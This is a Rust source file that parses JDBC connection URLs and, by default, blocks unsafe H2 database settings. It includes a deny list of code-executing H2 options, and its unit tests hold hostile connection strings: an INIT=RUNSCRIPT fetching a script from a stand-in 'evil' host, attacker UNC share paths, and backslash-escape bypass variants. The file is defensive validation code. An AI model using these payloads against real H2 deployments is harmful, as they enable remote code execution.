use ristretto_resolver::ArtifactCoordinate;
use rsql_driver::{Error, Result, redact_url};
use std::ffi::OsStr;
use std::fmt;
use std::path::PathBuf;
use url::form_urlencoded;

/// JVM and Maven options are removed from the URL before it is passed to JDBC.
#[derive(Clone)]
pub struct Options {
    pub url: String,
    pub driver: Option<String>,
    pub classpath: Vec<PathBuf>,
    pub dependencies: Vec<ArtifactCoordinate>,
    pub enable_native_access: bool,
    pub allow_unsafe_h2: bool,
}

impl fmt::Debug for Options {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("Options")
            .field("url", &redact_url(&self.url))
            .field("driver", &self.driver)
            .field("classpath", &self.classpath)
            .field("dependencies", &self.dependencies)
            .field("enable_native_access", &self.enable_native_access)
            .field("allow_unsafe_h2", &self.allow_unsafe_h2)
            .finish()
    }
}

fn parse_bool_option(name: &str, value: &str) -> Result<bool> {
    match value.to_ascii_lowercase().as_str() {
        "true" | "1" => Ok(true),
        "false" | "0" => Ok(false),
        _ => Err(Error::invalid_url(format!(
            "Invalid JDBC boolean option '{name}={value}'; expected true or false"
        ))),
    }
}

fn strip_h2_vfs_prefixes(mut target: &str) -> &str {
    loop {
        let lower = target.to_ascii_lowercase();
        if let Some(rest) = lower.strip_prefix("split:") {
            let after_split = target.get(6..).unwrap_or("");
            if let Some((digits, _)) = rest.split_once(':')
                && !digits.is_empty()
                && digits.bytes().all(|b| b.is_ascii_digit())
            {
                target = after_split.get(digits.len() + 1..).unwrap_or("");
            } else {
                target = after_split;
            }
            continue;
        }
        let prefix_len = if lower.starts_with("niomapped:") {
            Some(10)
        } else if lower.starts_with("async:")
            || lower.starts_with("retry:")
            || lower.starts_with("cache:")
        {
            Some(6)
        } else if lower.starts_with("file:") {
            Some(5)
        } else if lower.starts_with("nio:") || lower.starts_with("zip:") {
            Some(4)
        } else {
            None
        };
        if let Some(len) = prefix_len {
            target = target.get(len..).unwrap_or("");
        } else {
            break;
        }
    }
    target
}

fn validate_h2_file_target(database: &str) -> Result<()> {
    let target = database.split_once(';').map_or(database, |(path, _)| path);
    if target.contains('\0') || target.to_ascii_lowercase().contains("%00") {
        return Err(Error::invalid_url("H2 database path contains a NUL byte"));
    }
    let lower = target.to_ascii_lowercase();
    if lower.starts_with("mem:") || lower.starts_with("tcp:") || lower.starts_with("ssl:") {
        return Ok(());
    }
    let path_part = strip_h2_vfs_prefixes(target);
    if path_part.starts_with("//")
        || path_part.starts_with("\\\\")
        || path_part.starts_with("/\\")
        || path_part.starts_with("\\/")
    {
        return Err(Error::invalid_url(
            "H2 file path cannot use Windows UNC or device namespace prefixes",
        ));
    }
    for component in path_part.split(['/', '\\']) {
        if !component.is_empty() && rsql_driver::is_windows_reserved_device_name(component) {
            return Err(Error::invalid_url(format!(
                "H2 file path contains reserved Windows device name '{component}'"
            )));
        }
    }
    Ok(())
}

/// Splits an H2 URL settings suffix on unescaped `;` while unescaping `\c -> c`, matching
/// H2's `org.h2.util.StringUtils.arraySplit(settings, ';', false)`.
///
/// Also reports whether any escaped delimiter (`\;` or `\=`) was encountered.
fn h2_array_split_semicolon(settings: &str) -> (Vec<String>, bool) {
    let mut segments = Vec::new();
    let mut current = String::with_capacity(settings.len());
    let mut has_escaped_delim = false;
    let mut chars = settings.chars();
    while let Some(ch) = chars.next() {
        if ch == ';' {
            segments.push(std::mem::take(&mut current));
        } else if ch == '\\' {
            if let Some(next) = chars.next() {
                if matches!(next, ';' | '=') {
                    has_escaped_delim = true;
                }
                current.push(next);
            } else {
                current.push('\\');
            }
        } else {
            current.push(ch);
        }
    }
    segments.push(current);
    (segments, has_escaped_delim)
}

fn check_h2_url_segment(segment: &str) -> Result<()> {
    let trimmed = segment.trim();
    let upper = trimmed.to_ascii_uppercase();
    let (key, val) = upper
        .split_once('=')
        .map_or((upper.as_str(), ""), |(k, v)| (k.trim(), v.trim()));
    let normalized_ws: String = upper.split_whitespace().collect::<Vec<_>>().join(" ");
    let is_unsafe_file_lock = key == "FILE_LOCK" && val == "SOCKET";
    if matches!(
        key,
        "INIT"
            | "TRACE_LEVEL_FILE"
            | "AUTO_SERVER"
            | "JMX"
            | "SCRIPT"
            | "DATABASE_EVENT_LISTENER"
            | "JAVA_OBJECT_SERIALIZER"
            | "AUTHENTICATOR"
            | "AUTHREALM"
    ) || is_unsafe_file_lock
        || normalized_ws.contains("RUNSCRIPT")
        || normalized_ws.contains("CREATE ALIAS")
    {
        return Err(Error::invalid_url(format!(
            "Unsafe H2 JDBC URL setting '{key}' is rejected by default; pass ?allow_unsafe_h2=true to explicitly allow it"
        )));
    }
    Ok(())
}

pub(crate) fn validate_h2_url_safety(jdbc_url: &str, allow_unsafe_h2: bool) -> Result<()> {
    if !jdbc_url.to_ascii_lowercase().starts_with("jdbc:h2:") {
        return Ok(());
    }
    let database = jdbc_url.get(8..).unwrap_or("");
    validate_h2_file_target(database)?;
    if allow_unsafe_h2 {
        return Ok(());
    }
    // H2 splits everything after the first `;` via `StringUtils.arraySplit(s, ';', false)`,
    // which strips `\` before any following character (`\c -> c`) and treats `\;` as a literal
    // `;`, and does NOT treat `?` as a query delimiter. Inspect both raw and H2-unescaped
    // segments, and reject backslashes in setting keys or escaped delimiters (`\;`, `\=`).
    if let Some((_, settings)) = jdbc_url.split_once(';') {
        let (unescaped_segments, has_escaped_delim) = h2_array_split_semicolon(settings);
        if has_escaped_delim {
            return Err(Error::invalid_url(
                "Escaped ';' or '=' in H2 JDBC URL settings is rejected by default; pass ?allow_unsafe_h2=true to explicitly allow it",
            ));
        }
        for raw_segment in settings.split(';') {
            let raw_key = raw_segment.split_once('=').map_or(raw_segment, |(k, _)| k);
            if raw_key.contains('\\') {
                return Err(Error::invalid_url(
                    "Backslash escape in H2 JDBC URL setting key is rejected by default; pass ?allow_unsafe_h2=true to explicitly allow it",
                ));
            }
            check_h2_url_segment(raw_segment)?;
        }
        for segment in &unescaped_segments {
            check_h2_url_segment(segment)?;
        }
    }
    if jdbc_url.contains('?') {
        return Err(Error::invalid_url(
            "Unknown '?' query parameters on H2 JDBC URLs are rejected by default; pass ?allow_unsafe_h2=true to explicitly allow them",
        ));
    }
    Ok(())
}

impl Options {
    /// Parse a JDBC URL, preserving database-specific parameters verbatim.
    ///
    /// # Errors
    /// Returns an error for an invalid JDBC URL, Maven coordinate, or JVM option.
    pub fn parse(url: &str) -> Result<Self> {
        Self::parse_with_classpath(url, std::env::var_os("CLASSPATH").as_deref())
    }

    /// Parse a JDBC URL without falling back to the ambient `CLASSPATH` environment variable.
    ///
    /// # Errors
    /// Returns an error for an invalid JDBC URL, Maven coordinate, or JVM option.
    pub fn parse_without_env_classpath(url: &str) -> Result<Self> {
        Self::parse_with_classpath(url, None)
    }

    fn parse_with_classpath(url: &str, default_classpath: Option<&OsStr>) -> Result<Self> {
        let (base, query) = url.split_once('?').unwrap_or((url, ""));
        let Some((protocol, _)) = base.strip_prefix("jdbc:").and_then(|s| s.split_once(':')) else {
            return Err(Error::invalid_url("Expected jdbc:<subprotocol>:<database>"));
        };
        if protocol.is_empty() {
            return Err(Error::invalid_url("Missing JDBC subprotocol"));
        }
        let mut options = Self {
            url: base.into(),
            driver: None,
            classpath: Vec::new(),
            dependencies: Vec::new(),
            enable_native_access: false,
            allow_unsafe_h2: false,
        };
        let mut seen_enable_native: Option<bool> = None;
        let mut seen_allow_unsafe_h2: Option<bool> = None;
        let mut database_parameters = Vec::new();
        for parameter in query.split('&').filter(|s| !s.is_empty()) {
            for (key, value) in form_urlencoded::parse(parameter.as_bytes()) {
                match key.as_ref() {
                    "driver" | "driver_class" => {
                        if value.is_empty() || options.driver.is_some() {
                            return Err(Error::invalid_url(
                                "Specify one nonempty JDBC driver class",
                            ));
                        }
                        options.driver = Some(value.into_owned());
                    }
                    "dependency" => {
                        options.dependencies.push(value.parse().map_err(|error| {
                            Error::invalid_url(format!("Invalid JDBC Maven dependency: {error}"))
                        })?);
                    }
                    "classpath" => {
                        if value.is_empty() {
                            return Err(Error::invalid_url("JDBC classpath cannot be empty"));
                        }
                        options
                            .classpath
                            .extend(std::env::split_paths(value.as_ref()));
                    }
                    "enable_native_access" => {
                        let parsed = parse_bool_option("enable_native_access", value.as_ref())?;
                        if seen_enable_native.is_some_and(|prev| prev != parsed) {
                            return Err(Error::invalid_url(
                                "Conflicting duplicate JDBC option 'enable_native_access'",
                            ));
                        }
                        seen_enable_native = Some(parsed);
                        options.enable_native_access = parsed;
                    }
                    "allow_unsafe_h2" => {
                        let parsed = parse_bool_option("allow_unsafe_h2", value.as_ref())?;
                        if seen_allow_unsafe_h2.is_some_and(|prev| prev != parsed) {
                            return Err(Error::invalid_url(
                                "Conflicting duplicate JDBC option 'allow_unsafe_h2'",
                            ));
                        }
                        seen_allow_unsafe_h2 = Some(parsed);
                        options.allow_unsafe_h2 = parsed;
                    }
                    _ => database_parameters.push(parameter),
                }
            }
        }
        if !database_parameters.is_empty() {
            options.url.push('?');
            options.url.push_str(&database_parameters.join("&"));
        }
        validate_h2_url_safety(&options.url, options.allow_unsafe_h2)?;
        if options.classpath.is_empty()
            && let Some(classpath) = default_classpath
        {
            options.classpath.extend(std::env::split_paths(classpath));
        }
        Ok(options)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn preserves_jdbc_parameters() -> Result<()> {
        let options = Options::parse(
            "jdbc:postgresql://localhost/db?ssl=true&driver=org.postgresql.Driver&user=a%2Bb&classpath=%2Ftmp%2Fmy+driver.jar",
        )?;
        assert_eq!(
            options.url,
            "jdbc:postgresql://localhost/db?ssl=true&user=a%2Bb"
        );
        assert_eq!(options.driver.as_deref(), Some("org.postgresql.Driver"));
        assert_eq!(options.classpath, [PathBuf::from("/tmp/my driver.jar")]);
        Ok(())
    }

    #[test]
    fn optional_driver_and_h2_settings() -> Result<()> {
        let options = Options::parse("jdbc:h2:mem:test;DB_CLOSE_DELAY=-1")?;
        assert!(options.driver.is_none());
        assert_eq!(options.url, "jdbc:h2:mem:test;DB_CLOSE_DELAY=-1");
        Ok(())
    }

    #[test]
    fn dependencies_and_classpath_preserve_database_options() -> Result<()> {
        let options = Options::parse(
            "jdbc:postgresql://localhost/db?dependency=org.postgresql%3Apostgresql%3A42.7.13&user=a%2Bb&dependency=example:extension:jar:all:1.0&classpath=local.jar&ssl=true",
        )?;
        assert_eq!(
            options.url,
            "jdbc:postgresql://localhost/db?user=a%2Bb&ssl=true"
        );
        assert_eq!(options.classpath, [PathBuf::from("local.jar")]);
        assert_eq!(
            options
                .dependencies
                .iter()
                .map(ToString::to_string)
                .collect::<Vec<_>>(),
            [
                "org.postgresql:postgresql:42.7.13",
                "example:extension:jar:all:1.0"
            ]
        );
        Ok(())
    }

    #[test]
    fn rejects_invalid_options() {
        for url in [
            "h2:mem:",
            "jdbc:",
            "jdbc::db",
            "jdbc:h2:mem:?driver=",
            "jdbc:h2:mem:?driver=A&driver_class=B",
            "jdbc:h2:mem:?classpath=",
            "jdbc:h2:mem:?dependency=",
            "jdbc:h2:mem:?dependency=group:artifact",
            "jdbc:h2:mem:?dependency=group:artifact:",
            "jdbc:h2:mem:?dependency=group:artifact:..%2Fescape",
        ] {
            assert!(Options::parse(url).is_err(), "{url}");
        }
    }

    #[test]
    fn falls_back_to_default_classpath_when_unset_in_url() {
        let joined = std::env::join_paths(["a.jar", "b.jar"]).expect("join paths");
        let options = Options::parse_with_classpath("jdbc:sqlite::memory:", Some(&joined))
            .expect("valid URL");
        assert_eq!(
            options.classpath,
            [PathBuf::from("a.jar"), PathBuf::from("b.jar")]
        );
        let overridden = Options::parse_with_classpath(
            "jdbc:sqlite::memory:?classpath=explicit.jar",
            Some(&joined),
        )
        .expect("valid URL");
        assert_eq!(overridden.classpath, [PathBuf::from("explicit.jar")]);
    }

    #[test]
    fn options_debug_redacts_credentials() -> Result<()> {
        let h2 = Options::parse("jdbc:h2:mem:test;USER=sa;PASSWORD=SuperSecretH2")?;
        let h2_dbg = format!("{h2:?}");
        assert!(!h2_dbg.contains("SuperSecretH2"));
        assert!(h2_dbg.contains("PASSWORD=***"));

        let pg = Options::parse("jdbc:postgresql://user:PgSecret@localhost:5432/db")?;
        let pg_dbg = format!("{pg:?}");
        assert!(!pg_dbg.contains("PgSecret"));
        assert!(pg_dbg.contains("user:***@localhost:5432/db"));
        Ok(())
    }

    #[test]
    fn rejects_unsafe_h2_url_settings_by_default() -> Result<()> {
        for url in [
            "jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://evil/x.sql'",
            "jdbc:h2:mem:test;init=CREATE ALIAS exec AS 'void f() {}'",
            "jdbc:h2:mem:test;TRACE_LEVEL_FILE=4",
            "jdbc:h2:mem:test;AUTO_SERVER=TRUE",
            "jdbc:h2:mem:test;JMX=TRUE",
            "jdbc:h2:mem:test;SCRIPT=evil.sql",
            "jdbc:h2:mem:test;DATABASE_EVENT_LISTENER='com.evil.Listener'",
            "jdbc:h2:mem:test;JAVA_OBJECT_SERIALIZER='com.evil.Ser'",
            "jdbc:h2:mem:test;AUTHENTICATOR=TRUE",
            "jdbc:h2:mem:test;AUTHREALM=evil",
            "jdbc:h2:mem:test;FILE_LOCK=SOCKET",
            "jdbc:h2:mem:test?allow_unsafe_h2=false&allow_unsafe_h2=true",
            "jdbc:sqlite::memory:?enable_native_access=false&enable_native_access=true",
            "jdbc:h2:mem:test?x=1;INIT=RUNSCRIPT FROM 'http://evil/x.sql'",
            "jdbc:h2:mem:test?x=1;TRACE_LEVEL_FILE=4",
            "jdbc:h2:mem:test?x=1;AUTO_SERVER=TRUE",
            "jdbc:h2:mem:test?unknown_param=1",
            "jdbc:h2://attacker/share/db",
            "jdbc:h2:\\\\attacker\\share\\db",
            "jdbc:h2:/\\attacker\\share\\db",
            "jdbc:h2:\\/attacker/share/db",
            "jdbc:h2:nio://attacker/share/db",
            "jdbc:h2:nioMapped:file://attacker/share/db",
            "jdbc:h2:split:22://attacker/share/db",
            "jdbc:h2:zip:file:CON",
            "jdbc:h2:C:CON",
            "jdbc:h2:./CON:stream",
            "jdbc:h2:./CON .mv.db",
            "jdbc:h2:./test%00.db",
        ] {
            assert!(Options::parse(url).is_err(), "{url}");
        }
        let allowed = Options::parse("jdbc:h2:mem:test;INIT=SELECT 1?allow_unsafe_h2=true")?;
        assert!(allowed.allow_unsafe_h2);
        assert_eq!(allowed.url, "jdbc:h2:mem:test;INIT=SELECT 1");

        let native = Options::parse("jdbc:sqlite::memory:?enable_native_access=true")?;
        assert!(native.enable_native_access);
        assert_eq!(native.url, "jdbc:sqlite::memory:");
        Ok(())
    }

    #[test]
    fn rejects_h2_backslash_unescape_bypasses_and_preserves_safe_backslashes() -> Result<()> {
        assert_eq!(
            h2_array_split_semicolon(r"\INIT=CREATE TABLE t(id INT);I\NIT=R\UNSCRIPT"),
            (
                vec![
                    "INIT=CREATE TABLE t(id INT)".to_string(),
                    "INIT=RUNSCRIPT".to_string(),
                ],
                false,
            )
        );
        assert_eq!(
            h2_array_split_semicolon(r"INIT\=SELECT 1;A=b\;c;D=e\\;F=g\"),
            (
                vec![
                    "INIT=SELECT 1".to_string(),
                    "A=b;c".to_string(),
                    r"D=e\".to_string(),
                    r"F=g\".to_string(),
                ],
                true,
            )
        );

        for url in [
            r"jdbc:h2:mem:test;\INIT=CREATE TABLE t(id INT)",
            r"jdbc:h2:mem:test;I\NIT=R\UNSCRIPT FROM 'script.sql'",
            r"jdbc:h2:mem:test;INIT\=CREATE TABLE t(id INT)",
            r"jdbc:h2:mem:test;\AUTO_SERVER=TRUE",
            r"jdbc:h2:mem:test;FILE_LOCK=\SOCKET",
            r"jdbc:h2:mem:test;FILE\_LOCK=SOCKET",
            r"jdbc:h2:mem:test;FILE_LOCK=SO\CKET",
            r"jdbc:h2:mem:test;DB_CLOSE_DELAY=-1\\;INIT=SELECT 1",
            r"jdbc:h2:mem:test;DB_CLOSE_DELAY=-1\;SELECT 1",
            r"jdbc:h2:mem:test;DB_CLOSE_DELAY=-1;FOO=R\UNSCRIPT FROM 'x.sql'",
            r"jdbc:h2:mem:test;DB_CLOSE_DELAY=-1;FOO=CREA\TE ALI\AS pwn",
            r"jdbc:h2:mem:test\;INIT=SELECT 1",
        ] {
            assert!(
                Options::parse(url).is_err(),
                "H2 backslash bypass must be rejected: {url}"
            );
        }

        // Legitimate Windows file paths before `;` and safe password backslashes remain allowed.
        let win_path = Options::parse(r"jdbc:h2:C:\data\app_db;DB_CLOSE_DELAY=-1")?;
        assert_eq!(win_path.url, r"jdbc:h2:C:\data\app_db;DB_CLOSE_DELAY=-1");

        let pw_backslash = Options::parse(r"jdbc:h2:mem:test;USER=sa;PASSWORD=a\\b")?;
        assert_eq!(pw_backslash.url, r"jdbc:h2:mem:test;USER=sa;PASSWORD=a\\b");

        // Explicit opt-in still permits escaped H2 settings.
        let allowed = Options::parse(r"jdbc:h2:mem:test;\INIT=SELECT 1?allow_unsafe_h2=true")?;
        assert!(allowed.allow_unsafe_h2);
        assert_eq!(allowed.url, r"jdbc:h2:mem:test;\INIT=SELECT 1");
        Ok(())
    }
}
